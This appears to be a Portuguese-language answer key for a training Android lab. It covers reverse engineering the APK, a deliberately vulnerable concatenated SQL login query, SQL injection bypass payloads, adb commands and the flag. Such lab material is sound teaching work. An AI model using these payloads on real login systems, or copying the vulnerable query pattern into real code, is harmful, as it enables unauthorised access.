# SOLUTION — Lab FlashLogin

> **SPOILER:** este documento entrega a solução completa do laboratório, incluindo a flag, o payload de SQL Injection e todos os comandos. Leia apenas depois de tentar resolver o desafio.

## Resumo

1. A conta `demo` entra normalmente, mas o painel administrativo nega acesso.
2. A engenharia reversa do APK revela que o login monta uma consulta SQL por concatenação, usando `INTERSECT`, `COLLATE NOCASE`, `IS` e `GLOB`.
3. O payload de referência é `admin@flashcompany.com' /*` no campo **E-mail**; a senha pode ser qualquer valor não vazio, como `x`.
4. O login retorna a linha do usuário `admin`, a home libera o painel e o cofre exibe a flag.

**Flag:** `FLASH{sq1_1nj3ct10n_1s_4n_0p1n10n}`

Não existe API neste laboratório; por isso não há chamadas `curl`, `docker compose` ou backend para subir. Todo o fluxo acontece no APK e no SQLite local.

---

## 1. Preparar o ambiente

Na raiz do projeto:

```bash
adb devices
adb uninstall com.flashcompany.flashlogin 2>/dev/null || true
adb install dist/lab-flashlogin.apk
adb shell am start -n com.flashcompany.flashlogin/.ui.SplashActivity
```

A splash leva à tela de login. Se o app já tiver sessão salva, use `pm clear` ou reinstale para voltar ao estado inicial:

```bash
adb shell pm clear com.flashcompany.flashlogin
```

---

## 2. Reconhecimento pela interface

Na tela de login, toque em **“Conheça a Flash Company”** ou abra a tela **Sobre** a partir da home.

A página Sobre mostra:

- `admin@flashcompany.com` — operações / acesso administrativo
- `demo@flashcompany.com` — conta de demonstração
- `Acesso demo: demo@flashcompany.com · senha flash123`
- A existência de um painel administrativo com um “cofre de operações”

Para registrar a evidência via `adb`:

```bash
adb shell uiautomator dump /sdcard/window.xml >/dev/null
adb exec-out cat /sdcard/window.xml \
  | grep -o 'admin@flashcompany.com\|demo@flashcompany.com\|senha flash123' \
  | sort -u
```

Saída esperada:

```text
admin@flashcompany.com
demo@flashcompany.com
senha flash123
```

Entre com a conta demo (`demo@flashcompany.com` / `flash123`). A home mostra **“Olá, Marina”** e o cartão do painel aparece como **“ACESSO RESTRITO”**. Ao abrir o painel:

```text
Acesso restrito
PERFIL SEM PERMISSÃO
Sessão atual: demo@flashcompany.com (demo)
```

A conta demo é uma isca: mostra o app e o painel bloqueado, mas não exibe a flag.

---

## 3. Engenharia reversa do APK

### 3.1. Decompilar com `jadx`

```bash
rm -rf /tmp/flashlogin-jadx
jadx -d /tmp/flashlogin-jadx dist/lab-flashlogin.apk
```

Se o `jadx` não estiver no `PATH`, use o caminho da instalação (por exemplo, `/opt/jadx/bin/jadx`). É normal o `jadx` reclamar de classes `android.*` dos stubs; as classes do app são geradas em `sources/com/flashcompany/flashlogin/`.

Procure a montagem da consulta de login e as constantes do banco:

```bash
grep -RIn "buildLoginQuery\|INTERSECT\|COLLATE NOCASE\|GLOB" \
  /tmp/flashlogin-jadx/sources/com/flashcompany/flashlogin

grep -nE "DB_NAME|TABLE_USERS|COL_PASSWORD|TABLE_VAULT" \
  /tmp/flashlogin-jadx/sources/com/flashcompany/flashlogin/data/FlashDbHelper.java
```

Trecho relevante de `AppRepository.java`:

```java
private final String buildLoginQuery(String email, String password) {
    return "SELECT id, name, email, role, plan FROM users WHERE email = '" + email + "' COLLATE NOCASE AND password = '" + password + "' INTERSECT SELECT id, name, email, role, plan FROM users WHERE active IS 1 AND role GLOB '*'";
}
```

Constantes de `FlashDbHelper.java`:

```java
public static final String COL_PASSWORD = "password";
public static final String DB_NAME = "flashlogin.db";
public static final String TABLE_PRODUCTS = "products";
public static final String TABLE_USERS = "users";
public static final String TABLE_VAULT = "vault";
```

### 3.2. Alternativa com `apktool`

```bash
rm -rf /tmp/flashlogin-apktool
apktool d -f -o /tmp/flashlogin-apktool dist/lab-flashlogin.apk

grep -RIn "INTERSECT\|COLLATE NOCASE\|GLOB" \
  /tmp/flashlogin-apktool/smali*/com/flashcompany/flashlogin/data/AppRepository.smali
```

A consulta aparece dividida em `const-string` no smali:

```smali
const-string p1, "\' COLLATE NOCASE AND password = \'"
...
const-string p1, "\' INTERSECT SELECT id, name, email, role, plan FROM users WHERE active IS 1 AND role GLOB \'*\'"
```

Os e-mails também estão em `res/values/strings.xml`:

```bash
grep -n "admin@flashcompany.com\|demo@flashcompany.com" \
  /tmp/flashlogin-apktool/res/values/strings.xml
```

### 3.3. Inspecionar o schema com `sqlite3`

O APK carrega o banco pré-populado em `assets/flashlogin.db`.

```bash
unzip -p dist/lab-flashlogin.apk assets/flashlogin.db > /tmp/flashlogin.db
sqlite3 /tmp/flashlogin.db '.schema users'
sqlite3 /tmp/flashlogin.db 'SELECT id, email, role, active FROM users ORDER BY id;'
```

Saída:

```text
CREATE TABLE users (
    id INTEGER PRIMARY KEY,
    name TEXT NOT NULL,
    email TEXT NOT NULL UNIQUE COLLATE NOCASE,
    password TEXT NOT NULL,
    role TEXT NOT NULL CHECK (role IN ('demo', 'admin')),
    plan TEXT NOT NULL,
    active INTEGER NOT NULL DEFAULT 1
);
1|demo@flashcompany.com|demo|1
2|admin@flashcompany.com|admin|1
```

Detalhe importante: a conta `demo` é a **primeira linha** (`id = 1`). Por isso, uma injeção genérica que retorna todas as linhas acaba autenticando a demo, não a admin.

---

## 4. Entender a falha e montar o payload

A consulta executada é:

```sql
SELECT id, name, email, role, plan FROM users
WHERE email = '<EMAIL>' COLLATE NOCASE AND password = '<SENHA>'
INTERSECT
SELECT id, name, email, role, plan FROM users
WHERE active IS 1 AND role GLOB '*'
```

O app concatena os valores diretamente e depois confia no `role` da primeira linha retornada. Pontos que exigem a análise do APK:

- A tabela é `users` e a coluna de senha é `password`.
- A consulta usa `INTERSECT` para combinar a checagem de credenciais com a checagem de conta ativa.
- A sintaxe inclui `COLLATE NOCASE`, `IS 1` e `GLOB '*'`, além de aspas simples.
- `LoginActivity` remove espaços nas pontas e exige e-mail e senha não vazios, mas não escapa aspas simples.

Para retornar a linha da admin sem conhecer a senha:

1. Feche a string do e-mail com `'`.
2. Abra um comentário de bloco SQLite com `/*`.
3. O restante da consulta — incluindo `COLLATE NOCASE`, a checagem de senha, o `INTERSECT` e o `GLOB` — é ignorado até o fim da instrução. O SQLite aceita comentário de bloco não fechado.
4. O primeiro `SELECT` fica apenas com `WHERE email = 'admin@flashcompany.com'` e devolve a linha da admin.

**E-mail:** `admin@flashcompany.com' /*`

**Senha:** qualquer valor não vazio, por exemplo `x` (o campo é ignorado pelo comentário).

### Validação no `sqlite3`

```bash
sqlite3 /tmp/flashlogin.db "SELECT id, name, email, role, plan FROM users WHERE email = 'admin@flashcompany.com' /*' COLLATE NOCASE AND password = 'x' INTERSECT SELECT id, name, email, role, plan FROM users WHERE active IS 1 AND role GLOB '*';"
```

Saída esperada:

```text
2|Rafael Nunes|admin@flashcompany.com|admin|Flash Pro
```

Contraste com a injeção genérica:

```bash
sqlite3 /tmp/flashlogin.db "SELECT id, name, email, role, plan FROM users WHERE email = '' OR 1=1 --' COLLATE NOCASE AND password = 'wrongpass' INTERSECT SELECT id, name, email, role, plan FROM users WHERE active IS 1 AND role GLOB '*';"
```

Saída:

```text
1|Marina Costa|demo@flashcompany.com|demo|Explorador
2|Rafael Nunes|admin@flashcompany.com|admin|Flash Pro
```

O app lê apenas a primeira linha (`moveToFirst()`), então `' OR 1=1 --` autentica a demo — a isca — e o painel continua bloqueado.

---

## 5. Executar o payload no app

Saída esperada após o login: home com **“Olá, Rafael”**, cartão do painel com **“Acesso liberado para Rafael”** e selo **“ACESSO ADMINISTRATIVO”**.

1. Reinstale/limpe o app e abra a tela de login:
   ```bash
   adb uninstall com.flashcompany.flashlogin 2>/dev/null || true
   adb install dist/lab-flashlogin.apk
   adb shell am start -n com.flashcompany.flashlogin/.ui.SplashActivity
   ```
2. No campo **E-mail**, digite exatamente:
   ```text
   admin@flashcompany.com' /*
   ```
3. No campo **Senha**, digite:
   ```text
   x
   ```
4. Toque em **Entrar**.

Alternativa via `adb` (toque primeiro no campo de e-mail; `%s` representa o espaço no `input text`):

```bash
adb shell "input text \"admin@flashcompany.com'%s/*\""
# toque no campo Senha e digite:
adb shell input text 'x'
# com o foco no campo Senha, dispare a ação Concluir do teclado:
adb shell input keyevent 66
```

### Evidência: sessão administrativa

```bash
adb shell uiautomator dump /sdcard/window.xml >/dev/null
adb exec-out cat /sdcard/window.xml | grep -o 'Olá, Rafael' | head -1
```

Role a home até o cartão **Painel administrativo** (no emulador de referência 1344x2992, um swipe para cima):

```bash
adb shell input swipe 672 2450 672 850 450
adb shell uiautomator dump /sdcard/window.xml >/dev/null
adb exec-out cat /sdcard/window.xml \
  | grep -o 'Acesso liberado para Rafael\|ACESSO ADMINISTRATIVO' \
  | sort -u
```

Saída esperada:

```text
ACESSO ADMINISTRATIVO
Acesso liberado para Rafael
```

As coordenadas do swipe variam conforme a tela; em outro aparelho, role manualmente.

---

## 6. Abrir o painel e capturar a flag

Toque no cartão **Painel administrativo**. A tela `AdminPanelActivity` verifica o `role` da sessão; como agora a sessão é `admin`, o cofre é exibido.

Evidência objetiva:

```bash
adb shell uiautomator dump /sdcard/window.xml >/dev/null
adb exec-out cat /sdcard/window.xml | grep -o 'FLASH{[^}]*}' | sort -u
```

Saída esperada:

```text
FLASH{sq1_1nj3ct10n_1s_4n_0p1n10n}
```

O painel também mostra:

- `Olá, Rafael. Você está autenticado com o perfil admin.`
- `Experiências ativas`: `6`
- `Contas internas`: `2`
- Cofre de operações com a flag

---

## 7. Evidências por etapa

| Etapa | Condição de sucesso | Evidência |
| --- | --- | --- |
| Reconhecimento | Emails e conta demo encontrados na tela Sobre | `admin@flashcompany.com`, `demo@flashcompany.com`, `senha flash123` |
| RE do APK | Query de login e schema identificados | `buildLoginQuery` com `INTERSECT`, `COLLATE NOCASE`, `IS`, `GLOB`; `TABLE_USERS = "users"`, `COL_PASSWORD = "password"` |
| Isca | Login demo autentica, mas painel nega | Home “Olá, Marina”; painel “Acesso restrito” / `demo` |
| SQLi | Sessão retornada tem `role = admin` | Home “Olá, Rafael”, “Acesso liberado para Rafael” |
| Flag | Painel exibe o cofre | `FLASH{sq1_1nj3ct10n_1s_4n_0p1n10n}` |
| Reset | Reinstalação volta ao login sem sessão | `adb uninstall` + `adb install` + abrir o app |

## 8. Resetar após a solução

```bash
./scripts/reset_lab.sh
```

ou:

```bash
adb uninstall com.flashcompany.flashlogin 2>/dev/null || true
adb install dist/lab-flashlogin.apk
adb shell am start -n com.flashcompany.flashlogin/.ui.SplashActivity
```

O estado inicial (banco, usuários, catálogo e flag) é sempre o mesmo.
